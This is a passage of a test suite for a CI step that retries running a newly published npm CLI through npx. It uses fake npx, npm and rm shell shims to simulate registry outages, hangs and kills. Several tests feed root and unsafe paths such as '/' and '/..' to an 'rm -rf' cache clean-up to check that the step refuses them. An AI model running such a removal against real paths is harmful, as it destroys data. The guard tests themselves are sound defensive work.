      });

      expect(ended.status).toBe(0);
      expect(ended.stdout).toMatch(/code E503/);
      expect(ended.stdout).toMatch(
        /^@politburo\/cli@0\.9\.2 could not be fetched, as the registry did not answer, \d+ seconds after this step started; trying again in 1 seconds\.$/m,
      );
      expect(ended.stdout).toMatch(/^@politburo\/cli@0\.9\.2 ran from the registry, /m);
    }, 60_000);

    it("reads npm's own words for a version not in the registry as one not there yet", async () => {
      // No wait, so the first try ends it: this shows how the miss is read, and the test of the wait below shows the tries.
      const ended = await runStep({ version: "0.9.0", wait: 0, serve: () => undefined });

      expect(ended.status).toBe(1);
      expect(ended.stdout).toMatch(missing(String.raw`@politburo/cli@0\.9\.0`));
      expect(ended.stdout).toMatch(unchecked);
      expect(ended.stdout).not.toMatch(broken("0.9.0"));
    }, 60_000);

    it("waits out a registry that lists the version before it serves its tarball", async () => {
      const good = tarball("0.9.4", true);
      const ended = await runStep({
        version: "0.9.4",
        wait: 30,
        serve: () => ({ version: "0.9.4", tarball: good, tarballLate: true }),
      });

      expect(ended.status).toBe(0);
      expect(ended.stdout).toMatch(
        missing(String.raw`@politburo/cli@http://127\.0\.0\.1:\d+/politburo-cli-0\.9\.4\.tgz`),
      );
      expect(ended.stdout).toMatch(
        /^@politburo\/cli@0\.9\.4 is not on the registry yet, \d+ seconds after this step started; trying again in 1 seconds\.$/m,
      );
      expect(ended.stdout).toMatch(/^@politburo\/cli@0\.9\.4 ran from the registry, /m);
    }, 60_000);

    it("fails at once, as a possibly broken release, when the version is there and does not run", async () => {
      const failing = tarball("0.9.1", false);
      const ended = await runStep({
        version: "0.9.1",
        wait: 30,
        serve: () => ({ version: "0.9.1", tarball: failing }),
      });

      expect(ended.status).toBe(1);
      expect(ended.stdout).not.toMatch(/trying again/);
      expect(ended.stdout).toMatch(broken("0.9.1"));
    }, 60_000);

    it("fails at once, as a possibly broken release, when a dependency is not found", async () => {
      const good = tarball("0.9.3", true);
      const ended = await runStep({
        version: "0.9.3",
        wait: 30,
        serve: () => ({ version: "0.9.3", tarball: good, dependencies: { "@politburo/absent": "1.0.0" } }),
      });

      expect(ended.status).toBe(1);
      expect(ended.stdout).toMatch(/code E404/);
      expect(ended.stdout).not.toMatch(/trying again/);
      expect(ended.stdout).toMatch(broken("0.9.3"));
    }, 60_000);

    /** One answer of a fake `npx`: what it prints, its exit code, and how long it takes first. */
    type Answer = {
      readonly out: string;
      readonly code: number;
      readonly sleep?: number;
      /** Whether it ignores SIGTERM while it sleeps, as npm does partway through a download. */
      readonly ignoresTerm?: boolean;
      /**
       * Whether it leaves a folder in npx's cache before it sleeps, as npm killed between unpacking the CLI and
       * linking its command does. While the folder is there, every run fails as npx then does.
       */
      readonly leavesPartialInstall?: boolean;
      /** Whether it kills itself with SIGKILL at once, as the out-of-memory killer would. */
      readonly killsItself?: boolean;
    };

    /**
     * Runs the step with a fake `npx` ahead of the `PATH`, which gives the nth answer on its nth run and the last
     * answer on every run after: npm's error lines, without npm or a registry, and fast enough to count tries.
     */
    async function runFake(given: {
      readonly answers: readonly Answer[];
      readonly wait: number;
      readonly trySeconds?: number;
      readonly killSeconds?: number;
      /** Whether `rm` fails, as it may on a folder a process that outlived the kill still writes in. */
      readonly failingRemove?: boolean;
      /**
       * The path `npm config get cache` prints in place of the test's own, with `rm` recording what it was given,
       * so a test sees that the clean-up never removes `/_npx` or a folder under the working directory.
       */
      readonly cachePath?: string;
    }): Promise<{
      readonly status: number;
      readonly stdout: string;
      readonly seconds: number;
      /** What the fake `rm` of `cachePath` was given, a line per run, or undefined when it never ran. */
      readonly removed: string | undefined;
    }> {
      const home = mkdtempSync(join(scratch, "fake-"));
      const bin = join(home, "bin");
      mkdirSync(bin);
      // A global config that names the decoy cache: only the test's own `npm_config_cache` keeps the step's
      // clean-up from reaching it, as it would reach the cache a config on this machine names.
      writeFileSync(join(home, "global-npmrc"), `cache=${decoyCache}\n`);
      if (given.failingRemove === true) {
        writeFileSync(
          join(bin, "rm"),
          '#!/usr/bin/env bash\necho "rm: cannot remove: Device or resource busy" >&2\nexit 1\n',
        );
        chmodSync(join(bin, "rm"), 0o755);
      }
      if (given.cachePath !== undefined) {
        writeFileSync(join(bin, "cache-path"), `${given.cachePath}\n`);
        writeFileSync(
          join(bin, "npm"),
          '#!/usr/bin/env bash\nif [ "$*" = "config get cache" ]; then cat "$(dirname "$0")/cache-path"; exit 0; fi\nexit 1\n',
        );
        writeFileSync(join(bin, "rm"), '#!/usr/bin/env bash\nprintf \'%s\\n\' "$*" >> "$(dirname "$0")/removed"\n');
        chmodSync(join(bin, "npm"), 0o755);
        chmodSync(join(bin, "rm"), 0o755);
      }
      given.answers.forEach((answer, i) => {
        writeFileSync(join(bin, `answer-${i + 1}.out`), answer.out);
        writeFileSync(join(bin, `answer-${i + 1}.code`), String(answer.code));
        writeFileSync(join(bin, `answer-${i + 1}.sleep`), String(answer.sleep ?? 0));
        writeFileSync(join(bin, `answer-${i + 1}.term`), answer.ignoresTerm === true ? "" : "-");
        writeFileSync(join(bin, `answer-${i + 1}.partial`), answer.leavesPartialInstall === true ? "yes" : "");
        writeFileSync(join(bin, `answer-${i + 1}.kill`), answer.killsItself === true ? "yes" : "");
      });
      writeFileSync(
        join(bin, "npx"),
        [
          "#!/usr/bin/env bash",
          'here=$(dirname "$0")',
          'n=$(( $(cat "$here/count" 2>/dev/null || echo 0) + 1 ))',
          'echo "$n" > "$here/count"',
          `[ -e "$here/answer-$n.out" ] || n=${given.answers.length}`,
          'partial="$HOME/.npm/_npx/partial"',
          'if [ -e "$partial" ]; then echo "sh: 1: politburo: not found"; exit 127; fi',
          'if [ -n "$(cat "$here/answer-$n.kill")" ]; then kill -KILL $$; fi',
          'if [ -n "$(cat "$here/answer-$n.partial")" ]; then mkdir -p "$partial"; fi',
          // An answer that ignores SIGTERM becomes its sleep, which keeps the ignore across exec: some builds of
          // `timeout` send the kill to the command alone, not its process group, and a sleep left as a child
          // would hold the output open past it, which npm, downloading in its own process, does not.
          'if [ -z "$(cat "$here/answer-$n.term")" ]; then trap "" TERM; exec sleep "$(cat "$here/answer-$n.sleep")"; fi',
          'sleep "$(cat "$here/answer-$n.sleep")"',
          'cat "$here/answer-$n.out"',
          'exit "$(cat "$here/answer-$n.code")"',
          "",
        ].join("\n"),
      );
      chmodSync(join(bin, "npx"), 0o755);
      const started = performance.now();
      const ended = await new Promise<{ readonly status: number; readonly stdout: string }>((resolve) => {
        execFile(
          "bash",
          ["-e", "-c", script],
          {
            cwd: home,
            env: {
              PATH: `${bin}:${process.env.PATH ?? ""}`,
              HOME: home,
              npm_config_cache: join(home, ".npm"),
              npm_config_userconfig: join(home, "user-npmrc"),
              npm_config_globalconfig: join(home, "global-npmrc"),
              npm_config_update_notifier: "false",
              TAG: "cli-v0.9.0",
              WAIT_SECONDS: String(given.wait),
              PAUSE_SECONDS: "1",
              TRY_SECONDS: String(given.trySeconds ?? 30),
              KILL_SECONDS: String(given.killSeconds ?? 10),
            },
            timeout: 60_000,
          },
          (error, stdout) =>
            resolve({ status: error === null ? 0 : typeof error.code === "number" ? error.code : -1, stdout }),
        );
      });
      const removed = join(bin, "removed");
      return {
        ...ended,
        seconds: (performance.now() - started) / 1000,
        removed: existsSync(removed) ? readFileSync(removed, "utf8") : undefined,
      };
    }

    // The step waits in whole seconds of bash's own clock, which no test can fake, so the runs below, each with its own
    // fake npx and folder, wait side by side.
    const ran: Answer = { out: "0.9.0\n", code: 0 };
    const notAnswering =
      /^@politburo\/cli@0\.9\.0 could not be fetched, as the registry did not answer, \d+ seconds after this step started; trying again in 1 seconds\.$/m;

    it.concurrent("fails, saying the release is unchecked, when the version never appears within the wait, trying until then", async () => {
      const missing: Answer = { out: "npm error 404  '@politburo/cli@0.9.0' is not in this registry.\n", code: 1 };
      const ended = await runFake({ answers: [missing], wait: 8 });

      expect(ended.status).toBe(1);
      expect(ended.stdout).toMatch(unchecked);
      // A try a second, as the pause allows, until the wait: bounded by time, not by a count of tries.
      expect(ended.stdout.match(new RegExp(waiting.source, "gm"))?.length ?? 0).toBeGreaterThanOrEqual(3);
      // Bash counts `SECONDS` in whole seconds of the clock, so the wait can end up to a second early.
      expect(ended.seconds).toBeGreaterThanOrEqual(7);
      expect(ended.seconds).toBeLessThan(20);
    }, 60_000);

    for (const code of [
      "E500",
      "E503",
      "E408",
      "E420",
      "E429",
      "FETCH_ERROR",
      "ECONNRESET",
      "ETIMEDOUT",
      "EAI_AGAIN",
      "ENOTFOUND",
      "ECONNREFUSED",
      "ENETUNREACH",
      "EHOSTUNREACH",
      "ECONNECTIONTIMEOUT",
      "EIDLETIMEOUT",
      "ERESPONSETIMEOUT",
      "ETRANSFERTIMEOUT",
    ])
      it.concurrent(`waits out a registry that does not answer, as npm's ${code} says`, async () => {
        const ended = await runFake({
          answers: [{ out: `npm error code ${code}\nnpm error request failed\n`, code: 1 }, ran],
          wait: 30,
        });

        expect(ended.status).toBe(0);
        expect(ended.stdout).toMatch(notAnswering);
        expect(ended.stdout).toMatch(/^@politburo\/cli@0\.9\.0 ran from the registry, /m);
      }, 60_000);

    const hungAtEnd =
      /^::error::@politburo\/cli@0\.9\.0 was still not run after \d+ seconds, and a try did not finish within 1 seconds: the registry may not have answered, or the command itself may hang, so the release may be broken\.$/m;
    const pastBound =
      /^@politburo\/cli@0\.9\.0 did not finish within 1 seconds, as the registry did not answer or the command itself hung, \d+ seconds after this step started; trying again in 1 seconds\.$/m;

    it.concurrent("waits out a try that runs past its bound, as a registry that does not answer may", async () => {
      const ended = await runFake({ answers: [{ out: "", code: 0, sleep: 5 }, ran], wait: 30, trySeconds: 1 });

      expect(ended.status).toBe(0);
      expect(ended.stdout).toMatch(pastBound);
      expect(ended.stdout).toMatch(/^@politburo\/cli@0\.9\.0 ran from the registry, /m);
    }, 60_000);

    it.concurrent("kills a try that ignores the bound's SIGTERM, as npm does partway through a download, and tries again", async () => {
      const ended = await runFake({
        answers: [{ out: "", code: 0, sleep: 20, ignoresTerm: true }, ran],
        wait: 30,
        trySeconds: 1,
        killSeconds: 1,
      });

      expect(ended.status).toBe(0);
      expect(ended.stdout).toMatch(pastBound);
      expect(ended.stdout).toMatch(/^@politburo\/cli@0\.9\.0 ran from the registry, /m);
      // The bound and the kill's grace, a pause and a try: well short of the sleep the kill cut off.
      expect(ended.seconds).toBeLessThan(10);
    }, 60_000);

    it.concurrent("fails, saying the release may be broken, when every try runs past its bound until the wait ends", async () => {
      const ended = await runFake({ answers: [{ out: "", code: 0, sleep: 5 }], wait: 3, trySeconds: 1 });

      expect(ended.status).toBe(1);
      expect(ended.stdout).toMatch(pastBound);
      expect(ended.stdout).toMatch(hungAtEnd);
      expect(ended.stdout).not.toMatch(unchecked);
    }, 60_000);

    it.concurrent("still says the release may be broken when a try ran past its bound and a later one met another wait", async () => {
      const past: Answer = { out: "", code: 0, sleep: 5 };
      const notAnswered: Answer = { out: "npm error code E503\nnpm error request failed\n", code: 1 };
      const ended = await runFake({ answers: [past, past, notAnswered], wait: 12, trySeconds: 1 });

      expect(ended.status).toBe(1);
      expect(ended.stdout).toMatch(notAnswering);
      expect(ended.stdout).toMatch(hungAtEnd);
      expect(ended.stdout).not.toMatch(unchecked);
    }, 60_000);

    it.concurrent("clears what a killed try left in npx's cache, so the next try installs again", async () => {
      const ended = await runFake({
        answers: [{ out: "", code: 0, sleep: 20, ignoresTerm: true, leavesPartialInstall: true }, ran],
        wait: 30,
        trySeconds: 1,
        killSeconds: 1,
      });

      expect(ended.stdout).toMatch(pastBound);
      expect(ended.stdout).not.toMatch(/politburo: not found/);
      expect(ended.status).toBe(0);
      // The clean-up stayed in the test's own cache, though a global config named another.
      expect(existsSync(join(decoyCache, "_npx", "kept"))).toBe(true);
    }, 60_000);

    it.concurrent("says a failed clean-up of npx's cache and goes on waiting", async () => {
      const ended = await runFake({
        answers: [{ out: "", code: 0, sleep: 5 }, ran],
        wait: 30,
        trySeconds: 1,
        failingRemove: true,
      });

      expect(ended.stdout).toMatch(
        /^::warning::npx's cache could not be cleared after a try past its bound, so a later try may fail to find the command\.$/m,
      );
      expect(ended.stdout).not.toMatch(/^::error::/m);
      expect(ended.stdout).toMatch(/^@politburo\/cli@0\.9\.0 ran from the registry, /m);
      expect(ended.status).toBe(0);
    }, 60_000);

    for (const [what, cachePath] of [
      ["an empty cache path", ""],
      ["a cache path of spaces", "   "],
      ["the root as the cache path", "/"],
      ["the root's dot as the cache path", "/."],
      ["the root's parent as the cache path", "/.."],
      ["a cache path with a parent segment", "/tmp/../"],
      ["a relative cache path", "npm-cache"],
    ] as const)
      it.concurrent(`leaves ${what} alone, saying the clean-up failed, and goes on waiting`, async () => {
        const ended = await runFake({
          answers: [{ out: "", code: 0, sleep: 5 }, ran],
          wait: 30,
          trySeconds: 1,
          cachePath,
        });

        expect(ended.removed).toBeUndefined();
        expect(ended.stdout).toMatch(
          /^::warning::npx's cache could not be cleared after a try past its bound, so a later try may fail to find the command\.$/m,
        );
        expect(ended.stdout).toMatch(/^@politburo\/cli@0\.9\.0 ran from the registry, /m);
        expect(ended.status).toBe(0);
      }, 60_000);

    it.concurrent("clears the cache an absolute path names, as the fake npm prints it", async () => {
      // The same fake npm as the paths left alone, so their test fails for the path and not for the fake.
      const cache = mkdtempSync(join(scratch, "printed-cache-"));
      const ended = await runFake({
        answers: [{ out: "", code: 0, sleep: 5 }, ran],
        wait: 30,
        trySeconds: 1,
        cachePath: cache,
      });

      expect(ended.removed).toBe(`-rf ${cache}/_npx\n`);
      expect(ended.stdout).not.toMatch(/^::warning::/m);
      expect(ended.status).toBe(0);
    }, 60_000);

    it.concurrent("fails at once, as a possibly broken release, when the command itself exits 124 before its bound", async () => {
      // `timeout` passes the command's own code through, so only the time the try took tells this 124 from the
      // one `timeout` gives once its bound has passed, which the test of a try that runs past its bound holds.
      const ended = await runFake({ answers: [{ out: "", code: 124 }, ran], wait: 30, trySeconds: 30 });

      expect(ended.status).toBe(1);
      expect(ended.stdout).not.toMatch(/did not finish within/);
      expect(ended.stdout).not.toMatch(/trying again/);
      expect(ended.stdout).toMatch(broken("0.9.0"));
      expect(ended.seconds).toBeLessThan(10);
    }, 60_000);

    it.concurrent("fails at once, as a possibly broken release, when npx is killed before its bound", async () => {
      const ended = await runFake({
        answers: [{ out: "", code: 0, killsItself: true }, ran],
        wait: 30,
        trySeconds: 30,
      });

      expect(ended.status).toBe(1);
      expect(ended.stdout).not.toMatch(/trying again/);
      expect(ended.stdout).toMatch(broken("0.9.0"));
      expect(ended.seconds).toBeLessThan(10);
    }, 60_000);

    /** npm 10's and npm 11.21.3's lines for a missing package or tarball, as each prints them for `spec`. */
    const npmWords = {
      "npm 10": (spec: string) => `npm error code E404\nnpm error 404  '${spec}' is not in this registry.\n`,
      "npm 11.5.0 and later": (spec: string) =>
        `npm error code E404\nnpm error 404  The requested resource '${spec}' could not be found or you do not have permission to access it.\n`,
    } as const;

    for (const [npm, words] of Object.entries(npmWords)) {
      for (const [what, spec] of [
        ["this version", "@politburo/cli@0.9.0"],
        ["this version's tarball", "@politburo/cli@http://registry.test/politburo-cli-0.9.0.tgz"],
      ] as const)
        it.concurrent(`waits out ${what} missing, in ${npm}'s words, and runs it once it is there`, async () => {
          const ended = await runFake({ answers: [{ out: words(spec), code: 1 }, ran], wait: 30 });

          expect(ended.stdout).toMatch(waiting);
          expect(ended.stdout).toMatch(/^@politburo\/cli@0\.9\.0 ran from the registry, /m);
          expect(ended.status).toBe(0);
        }, 60_000);

      for (const [what, spec] of [
        ["a dependency", "@politburo/absent@1.0.0"],
        ["another package's tarball", "@politburo/absent@http://registry.test/absent-0.9.0.tgz"],
        ["another version's tarball", "@politburo/cli@http://registry.test/cli-0.8.0.tgz"],
        ["another version", "@politburo/cli@0.9.01"],
      ] as const)
        it.concurrent(`fails at once, as a possibly broken release, when ${npm} says ${what} is missing`, async () => {
          const ended = await runFake({ answers: [{ out: words(spec), code: 1 }, ran], wait: 30 });

          expect(ended.status).toBe(1);
          expect(ended.stdout).not.toMatch(/trying again/);
          expect(ended.stdout).toMatch(broken("0.9.0"));
        }, 60_000);
    }

    it.concurrent("fails at once, as a possibly broken release, when npm gives an error code for something else", async () => {
      const ended = await runFake({ answers: [{ out: "npm error code EINTEGRITY\n", code: 1 }, ran], wait: 30 });

      expect(ended.status).toBe(1);
      expect(ended.stdout).not.toMatch(/trying again/);
      expect(ended.stdout).toMatch(broken("0.9.0"));
    }, 60_000);
  });
});
